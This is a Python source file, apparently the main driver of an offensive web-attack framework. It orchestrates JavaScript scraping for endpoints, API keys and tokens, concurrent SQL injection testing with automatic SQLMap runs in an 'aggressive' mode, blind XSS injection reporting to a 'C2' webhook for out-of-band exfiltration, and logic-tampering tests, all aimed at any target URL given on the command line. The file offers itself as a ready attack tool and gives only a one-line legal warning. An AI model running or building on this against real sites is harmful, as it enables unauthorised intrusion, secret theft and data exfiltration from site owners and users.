"""
Advanced Red Team Orchestrator - Zero False Negatives
Main attack coordination engine with behavioral analysis

⚠️ Professional Bug Bounty & Penetration Testing Framework
"""

import asyncio
import logging
import sys
import argparse
import json
from datetime import datetime
from pathlib import Path
from typing import List, Dict, Optional
import httpx
from colorama import Fore, Style, init

# Import custom modules
sys.path.append(str(Path(__file__).parent))

from modules.js_analyzer import JSAnalyzer
from modules.advanced_sqli import AdvancedSQLiEngine, SQLiResult
from modules.blind_xss import BlindXSSEngine
from modules.logic_tester import LogicTester
from config import *

# Initialize colorama
init(autoreset=True)


class AdvancedOrchestrator:
    """
    Main orchestration engine
    Coordinates all attack modules with intelligent prioritization
    """
    
    def __init__(self, target: str, webhook_url: Optional[str] = None,
                 concurrency: int = 50, aggressive: bool = False):
        self.target = target
        self.webhook_url = webhook_url or C2_WEBHOOK_URL
        self.concurrency = concurrency
        self.aggressive = aggressive
        
        # Setup logging
        self.session_id = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.log_file = LOGS_DIR / f"advanced_{self.session_id}.log"
        
        logging.basicConfig(
            level=logging.INFO if not DEBUG_MODE else logging.DEBUG,
            format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
            handlers=[
                logging.FileHandler(self.log_file),
                logging.StreamHandler()
            ]
        )
        
        self.logger = logging.getLogger("AdvancedOrchestrator")
        
        # Initialize modules
        self.js_analyzer = JSAnalyzer(target)
        self.sqli_engine = AdvancedSQLiEngine()
        self.xss_engine = BlindXSSEngine(webhook_url=self.webhook_url)
        self.logic_tester = LogicTester()
        
        # Results storage
        self.results = {
            'target': target,
            'session_id': self.session_id,
            'timestamp': datetime.now().isoformat(),
            'js_recon': {},
            'sqli_findings': [],
            'xss_injections': [],
            'logic_vulns': [],
            'stats': {}
        }
        
        # Attack surface
        self.attack_surface: List[Dict] = []
        
        # Semaphore for rate limiting
        self.semaphore = asyncio.Semaphore(concurrency)
    
    def print_banner(self):
        """Print professional banner"""
        banner = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════════════╗
║                                                                      ║
║   {Fore.RED}██████╗ ███████╗██████╗     ████████╗███████╗ █████╗ ███╗   ███╗{Fore.CYAN}   ║
║   {Fore.RED}██╔══██╗██╔════╝██╔══██╗    ╚══██╔══╝██╔════╝██╔══██╗████╗ ████║{Fore.CYAN}   ║
║   {Fore.RED}██████╔╝█████╗  ██║  ██║       ██║   █████╗  ███████║██╔████╔██║{Fore.CYAN}   ║
║   {Fore.RED}██╔══██╗██╔══╝  ██║  ██║       ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║{Fore.CYAN}   ║
║   {Fore.RED}██║  ██║███████╗██████╔╝       ██║   ███████╗██║  ██║██║ ╚═╝ ██║{Fore.CYAN}   ║
║   {Fore.RED}╚═╝  ╚═╝╚══════╝╚═════╝        ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝{Fore.CYAN}   ║
║                                                                      ║
║          {Fore.YELLOW}Advanced Offensive Security Framework v2.0{Fore.CYAN}              ║
║          {Fore.GREEN}Zero False Negatives - Behavioral Analysis{Fore.CYAN}               ║
║                                                                      ║
╚══════════════════════════════════════════════════════════════════════╝

{Fore.YELLOW}[*] Target: {Fore.WHITE}{self.target}
{Fore.YELLOW}[*] Webhook: {Fore.WHITE}{self.webhook_url}
{Fore.YELLOW}[*] Concurrency: {Fore.WHITE}{self.concurrency} requests
{Fore.YELLOW}[*] Mode: {Fore.RED if self.aggressive else Fore.GREEN}{'AGGRESSIVE' if self.aggressive else 'STEALTH'}
{Fore.YELLOW}[*] Session: {Fore.WHITE}{self.session_id}

{Fore.RED}⚠️  LEGAL WARNING: Use ONLY on authorized targets!
{Style.RESET_ALL}
"""
        print(banner)
    
    async def phase1_deep_recon(self):
        """Phase 1: Deep JavaScript reconnaissance"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}[PHASE 1] {Fore.WHITE}Deep JavaScript Reconnaissance")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        self.logger.info("🚀 Phase 1: JS Deep Recon başlatılıyor...")
        
        try:
            report = await self.js_analyzer.deep_recon()
            self.results['js_recon'] = report
            
            # Build attack surface
            attack_surface = self.js_analyzer.get_attack_surface()
            self.attack_surface.extend(attack_surface)
            
            print(f"{Fore.GREEN}[✓] JavaScript Files: {report['stats']['total_js_files']}")
            print(f"{Fore.GREEN}[✓] Endpoints Discovered: {report['stats']['total_endpoints']}")
            print(f"{Fore.GREEN}[✓] Parameters Found: {report['stats']['total_parameters']}")
            print(f"{Fore.GREEN}[✓] Secrets Found: {report['stats']['total_secrets']}")
            
            # Show interesting findings
            if report['secrets']['api_keys']:
                print(f"\n{Fore.RED}[!] API Keys Found:")
                for key in report['secrets']['api_keys'][:5]:
                    print(f"    {Fore.YELLOW}→ {key[:30]}...")
            
            if report['secrets']['tokens']:
                print(f"\n{Fore.RED}[!] Tokens Found:")
                for token in report['secrets']['tokens'][:3]:
                    print(f"    {Fore.YELLOW}→ {token[:40]}...")
            
            self.logger.info(f"✅ Phase 1 complete: {len(self.attack_surface)} attack vectors identified")
            
        except Exception as e:
            self.logger.error(f"Phase 1 failed: {e}")
            print(f"{Fore.RED}[✗] Phase 1 failed: {e}")
    
    async def phase2_sqli_scan(self):
        """Phase 2: Advanced SQL Injection scanning"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}[PHASE 2] {Fore.WHITE}Advanced SQL Injection Detection")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        self.logger.info("🚀 Phase 2: SQLi scanning başlatılıyor...")
        
        if not self.attack_surface:
            print(f"{Fore.YELLOW}[!] No attack surface from Phase 1, using target URL")
            self.attack_surface = [(self.target, {})]
        
        total_findings = []
        
        # Test all endpoints concurrently with semaphore
        async def test_endpoint(url, params):
            async with self.semaphore:
                try:
                    results = await self.sqli_engine.test_url(url)
                    return results
                except Exception as e:
                    self.logger.error(f"SQLi test error: {e}")
                    return []
        
        # Batch process
        tasks = [test_endpoint(url, params) for url, params in self.attack_surface[:20]]  # Limit for performance
        results = await asyncio.gather(*tasks)
        
        for result_list in results:
            total_findings.extend(result_list)
        
        self.results['sqli_findings'] = [
            {
                'url': r.url,
                'parameter': r.parameter,
                'technique': r.technique,
                'confidence': r.confidence,
                'payload': r.payload,
                'details': r.details
            } for r in total_findings
        ]
        
        print(f"{Fore.GREEN}[✓] URLs Tested: {len(self.attack_surface[:20])}")
        print(f"{Fore.GREEN}[✓] Vulnerabilities Found: {len(total_findings)}")
        
        if total_findings:
            print(f"\n{Fore.RED}[!] SQL INJECTION VULNERABILITIES:")
            for i, finding in enumerate(total_findings, 1):
                print(f"\n{Fore.YELLOW}[{i}] {finding.url}")
                print(f"    Parameter: {Fore.WHITE}{finding.parameter}")
                print(f"    Technique: {Fore.WHITE}{finding.technique}")
                print(f"    Confidence: {Fore.RED}{finding.confidence*100:.1f}%")
                print(f"    Details: {Fore.WHITE}{finding.details}")
                
                # Auto-trigger SQLMap for high confidence findings
                if self.aggressive and finding.confidence >= 0.9:
                    print(f"    {Fore.CYAN}[*] Auto-triggering SQLMap...")
                    sqlmap_result = await self.sqli_engine.trigger_sqlmap(finding, dump=False)
                    if sqlmap_result['success']:
                        print(f"    {Fore.GREEN}[✓] SQLMap completed")
        
        self.logger.info(f"✅ Phase 2 complete: {len(total_findings)} SQLi vulnerabilities")
    
    async def phase3_blind_xss(self):
        """Phase 3: Blind XSS injection"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}[PHASE 3] {Fore.WHITE}Blind XSS & OOB Exfiltration")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        self.logger.info("🚀 Phase 3: Blind XSS injection başlatılıyor...")
        
        total_injections = []
        
        # Inject payloads into all discovered endpoints
        async def inject_endpoint(url, params):
            async with self.semaphore:
                try:
                    if params:
                        results = await self.xss_engine.inject_payloads(url, params)
                        return results
                except Exception as e:
                    self.logger.error(f"XSS injection error: {e}")
                return []
        
        tasks = [inject_endpoint(url, params) for url, params in self.attack_surface[:15]]
        results = await asyncio.gather(*tasks)
        
        for result_list in results:
            total_injections.extend(result_list)
        
        self.results['xss_injections'] = total_injections
        
        successful = len([i for i in total_injections if i.get('injected')])
        reflected = len([i for i in total_injections if i.get('reflected')])
        
        print(f"{Fore.GREEN}[✓] Payloads Injected: {successful}")
        print(f"{Fore.YELLOW}[!] Reflected Payloads: {reflected}")
        print(f"\n{Fore.CYAN}[*] Monitor webhook for hits: {self.webhook_url}")
        
        self.logger.info(f"✅ Phase 3 complete: {successful} payloads injected")
    
    async def phase4_logic_testing(self):
        """Phase 4: Logic vulnerability testing"""
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}[PHASE 4] {Fore.WHITE}Logic Vulnerability Testing")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        self.logger.info("🚀 Phase 4: Logic testing başlatılıyor...")
        
        all_logic_vulns = []
        
        # Test logic vulnerabilities
        async def test_logic(url, params):
            async with self.semaphore:
                try:
                    report = await self.logic_tester.comprehensive_logic_test(url)
                    return report.get('findings', [])
                except Exception as e:
                    self.logger.error(f"Logic test error: {e}")
                    return []
        
        tasks = [test_logic(url, params) for url, params in self.attack_surface[:10]]
        results = await asyncio.gather(*tasks)
        
        for finding_list in results:
            all_logic_vulns.extend(finding_list)
        
        self.results['logic_vulns'] = [
            {
                'type': v.vuln_type,
                'url': v.url,
                'parameter': v.parameter,
                'original_value': v.original_value,
                'tampered_value': v.tampered_value,
                'confidence': v.confidence,
                'details': v.details
            } for v in all_logic_vulns
        ]
        
        print(f"{Fore.GREEN}[✓] URLs Tested: {len(self.attack_surface[:10])}")
        print(f"{Fore.GREEN}[✓] Vulnerabilities Found: {len(all_logic_vulns)}")
        
        if all_logic_vulns:
            print(f"\n{Fore.RED}[!] LOGIC VULNERABILITIES:")
            for i, vuln in enumerate(all_logic_vulns, 1):
                print(f"\n{Fore.YELLOW}[{i}] {vuln.vuln_type.upper()}")
                print(f"    URL: {Fore.WHITE}{vuln.url}")
                print(f"    Parameter: {Fore.WHITE}{vuln.parameter}")
                print(f"    Original: {Fore.WHITE}{vuln.original_value}")
                print(f"    Tampered: {Fore.RED}{vuln.tampered_value}")
                print(f"    Confidence: {Fore.RED}{vuln.confidence*100:.1f}%")
                print(f"    Details: {Fore.WHITE}{vuln.details}")
        
        self.logger.info(f"✅ Phase 4 complete: {len(all_logic_vulns)} logic vulnerabilities")
    
    async def run_attack(self):
        """Execute full attack chain"""
        start_time = datetime.now()
        
        self.print_banner()
        
        try:
            # Execute all phases
            await self.phase1_deep_recon()
            await self.phase2_sqli_scan()
            await self.phase3_blind_xss()
            await self.phase4_logic_testing()
            
            # Calculate stats
            elapsed = (datetime.now() - start_time).total_seconds()
            
            self.results['stats'] = {
                'duration_seconds': elapsed,
                'total_endpoints_tested': len(self.attack_surface),
                'total_vulnerabilities': (
                    len(self.results['sqli_findings']) +
                    len([i for i in self.results['xss_injections'] if i.get('reflected')]) +
                    len(self.results['logic_vulns'])
                ),
                'critical_vulns': (
                    len([f for f in self.results['sqli_findings'] if f['confidence'] >= 0.9]) +
                    len([v for v in self.results['logic_vulns'] if v['confidence'] >= 0.9])
                )
            }
            
            # Print summary
            self.print_summary()
            
            # Save report
            self.save_report()
            
        except KeyboardInterrupt:
            self.logger.warning("Attack interrupted by user")
            print(f"\n{Fore.YELLOW}[!] Attack interrupted. Saving partial results...")
            self.save_report()
        except Exception as e:
            self.logger.error(f"Attack failed: {e}")
            print(f"\n{Fore.RED}[✗] Attack failed: {e}")
    
    def print_summary(self):
        """Print attack summary"""
        stats = self.results['stats']
        
        print(f"\n{Fore.CYAN}{'='*70}")
        print(f"{Fore.YELLOW}[SUMMARY] {Fore.WHITE}Attack Results")
        print(f"{Fore.CYAN}{'='*70}\n")
        
        print(f"{Fore.YELLOW}Duration: {Fore.WHITE}{stats['duration_seconds']:.2f} seconds")
        print(f"{Fore.YELLOW}Endpoints Tested: {Fore.WHITE}{stats['total_endpoints_tested']}")
        print(f"{Fore.YELLOW}Total Vulnerabilities: {Fore.RED}{stats['total_vulnerabilities']}")
        print(f"{Fore.YELLOW}Critical Findings: {Fore.RED}{stats['critical_vulns']}")
        
        print(f"\n{Fore.CYAN}By Category:")
        print(f"  {Fore.YELLOW}SQL Injection: {Fore.WHITE}{len(self.results['sqli_findings'])}")
        print(f"  {Fore.YELLOW}XSS Injected: {Fore.WHITE}{len([i for i in self.results['xss_injections'] if i.get('injected')])}")
        print(f"  {Fore.YELLOW}Logic Vulns: {Fore.WHITE}{len(self.results['logic_vulns'])}")
        print(f"  {Fore.YELLOW}Secrets Found: {Fore.WHITE}{self.results['js_recon'].get('stats', {}).get('total_secrets', 0)}")
        
        print(f"\n{Fore.GREEN}[✓] Report saved: {RESULTS_DIR / f'report_{self.session_id}.json'}")
        print(f"{Fore.GREEN}[✓] Logs saved: {self.log_file}\n")
    
    def save_report(self):
        """Save comprehensive report"""
        report_file = RESULTS_DIR / f"report_{self.session_id}.json"
        
        with open(report_file, 'w') as f:
            json.dump(self.results, f, indent=2, default=str)
        
        self.logger.info(f"Report saved: {report_file}")


async def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description="Advanced Red Team Framework - Zero False Negatives"
    )
    parser.add_argument('-t', '--target', required=True, help='Target URL')
    parser.add_argument('-w', '--webhook', help='Webhook URL for OOB exfiltration')
    parser.add_argument('-c', '--concurrency', type=int, default=50, 
                       help='Concurrent requests (default: 50)')
    parser.add_argument('-a', '--aggressive', action='store_true',
                       help='Aggressive mode (auto SQLMap, no delays)')
    
    args = parser.parse_args()
    
    # Create orchestrator
    orchestrator = AdvancedOrchestrator(
        target=args.target,
        webhook_url=args.webhook,
        concurrency=args.concurrency,
        aggressive=args.aggressive
    )
    
    # Run attack
    await orchestrator.run_attack()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Exiting...")
        sys.exit(0)
